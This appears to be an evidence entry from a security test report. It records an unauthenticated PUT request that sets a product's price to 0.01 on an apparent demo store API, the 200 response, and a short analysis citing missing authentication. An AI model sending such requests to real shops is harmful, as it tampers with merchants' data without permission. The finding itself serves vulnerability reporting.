## Evidence: unauth-product-update — Unauthenticated Product Modification

### Request
PUT /api/v1/products/16 HTTP/1.1
Host: duck-store.escape.tech
Content-Type: application/json

{"price":0.01}

### Response
HTTP/1.1 200 OK
Content-Type: application/json

{"id":16,"name":"unauth-prod","price":0.01,"stock":1}

### Analysis
The product update endpoint accepts unauthenticated requests and returns 200 with the modified price, proving missing authentication and authorization on catalog modification (CWE-306/CWE-862).
